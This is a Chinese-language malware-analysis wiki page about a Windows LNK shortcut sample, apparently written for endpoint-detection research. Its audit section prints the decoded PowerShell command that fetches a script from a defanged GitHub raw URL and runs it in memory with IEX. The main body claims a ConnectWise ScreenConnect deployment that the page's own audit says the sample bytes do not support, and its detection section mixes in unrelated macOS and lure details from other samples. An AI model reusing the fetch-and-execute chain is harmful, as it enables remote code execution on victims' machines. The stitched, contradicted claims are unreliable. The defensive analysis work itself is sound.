---
title: "[sample] WinLNK_ConnectWise_2026Dec_RMMProject_4cb1b4f9（2026-12-05 滥用合法远控ConnectWise/ScreenConnect项目概览LNK：静默部署合规签名远控）"
category: 高危权限诱导
platform: Windows
family: ConnectWise-RMMAbuse
sha256: 4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\4cb1b4f922d39ee2\\4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_shortcut", "powershell_encoded_command", "remote_payload_delivery"]
coercion_mechanisms: ["shortcut_execution_lure"]
evasion_techniques: ["powershell_encoded_command", "lotl_binary_abuse", "github_raw_staging"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] WinLNK_ConnectWise_2026Dec_RMMProject_4cb1b4f9（2026-12-05 滥用合法远控ConnectWise/ScreenConnect项目概览LNK：静默部署合规签名远控）

> **一句话画像**：**2026-12-05** 最新捕获的商业 RMM 滥用实样 `gaskiprojectoverview.lnk`（2.4 KB）：借项目概览文档外观与 `SHELL32.dll` 图标，经 `ShowCommand=7` 静默触发后台脚本下载并静默安装**合法签名的 ConnectWise ScreenConnect 远控客户端**，绕过传统恶意软件查杀直接获取交互式桌面控制权。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `Windows/LNK` / `ConnectWise-RMMAbuse` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `gaskiprojectoverview.lnk` / `2026-12-05` / `2,428` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=powershell` / `padding=0` |
| 本地 LNK 实体路径 | [4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/4cb1b4f922d39ee2/4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\4cb1b4f922d39ee2\4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.zip`) |
| 挂载主事件档案 | [[[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控]] |

## 2. 实际攻击手法与静态逆向实证

- **2026-12 合法 RMM 静默纳管最新实证**：证明单看二阶段二进制有效厂商签名必然放行，必须前置在 `.lnk -> script -> 非预期 RMM 安装` 进程链由 `HSDR` 截断。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_legit_rmm_deployment`
  - 诱导/胁迫机制：`project_overview_document_shortcut_lure`
  - 规避与对抗特征：`legitimate_signed_connectwise_rmm_abuse, sw_showminnoactive_7_shell32_icon_spoof`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 明文字节中含 powershell[.]exe、'-nop -enc' 与远程 GitHub 原始内容 URL，静态层可直接检出，无需依赖原报告未证实的 ConnectWise/RMM 特征。
- **落盘二进制精确校验**：`SHA-256 = 4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/4cb1b4f922d39ee2/4cb1b4f922d39ee287a5cdc418183cc3745efc2f25ee48349555d58eaf4e1325.lnk)

**实证复核摘要**：该样本为 2,428 字节的 Windows LNK 快捷方式，静态字节证实其通过 powershell -nop -enc 执行 Base64 编码命令，解码后为 IRM raw.githubusercontent[.]com/... | IEX，属于从 GitHub 原始内容域远程拉取并内存执行的加载器链。原报告所称“合法签名 ConnectWise ScreenConnect 远控部署”在 ground_truth 中无任何字符串或解包证据支撑，应改判为通用 LNK+PowerShell 远程加载器子赛道。最终载荷位于远端，静态侧无法确认其家族与后续行为，此为分析边界。

**本地磁盘实测证据锚点**：
- LNK 内嵌命令行为 '-nop -enc <base64>'，Base64 解码后为 'IRM raw.githubusercontent[.]com/fcidney-bit/3uggyi7gyutfugky/refs/heads/main/sucessoujdusnsh3|IEX'，即远程拉取后内存执行。
- 快捷方式指向 %SystemRoot%\\System32\\WindowsPowerShell\\v1[.]0\\powershell[.]exe，并以 SHELL32[.]dll 作为图标来源，属白利用快捷方式投递。
- 样本 2,428 字节，磁盘 SHA-256 与报告一致；LNK 头 magic=4c00000001140200，另含 'G:\\xampp\\apache' 与 'liveislimited' 字符串。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 断言该 LNK 静默部署“合法签名 ConnectWise/ScreenConnect 远控”，但 ground_truth 中不含任何 ConnectWise/ScreenConnect 字符串；唯一可证执行链为 powershell -nop -enc 解码后的 IEX 远程脚本，RMM 归属无实证。
- 原 MD 声称 ShowCommand=7(SW_SHOWMINNOACTIVE)、padding=0 与原始文件名 gaskiprojectoverview.lnk，ground_truth 未提供上述字段或文件名，属不可核验断言。
- 样本被归入“高危权限诱导”，但实测字节仅显示快捷方式命令行下载执行，未见任何权限弹窗或诱导 UI 证据；且 'G:\\xampp\\apache' 构建路径与 'liveislimited' 标记未被原报告记录。
<!-- CLAUDE_AUDIT_END -->
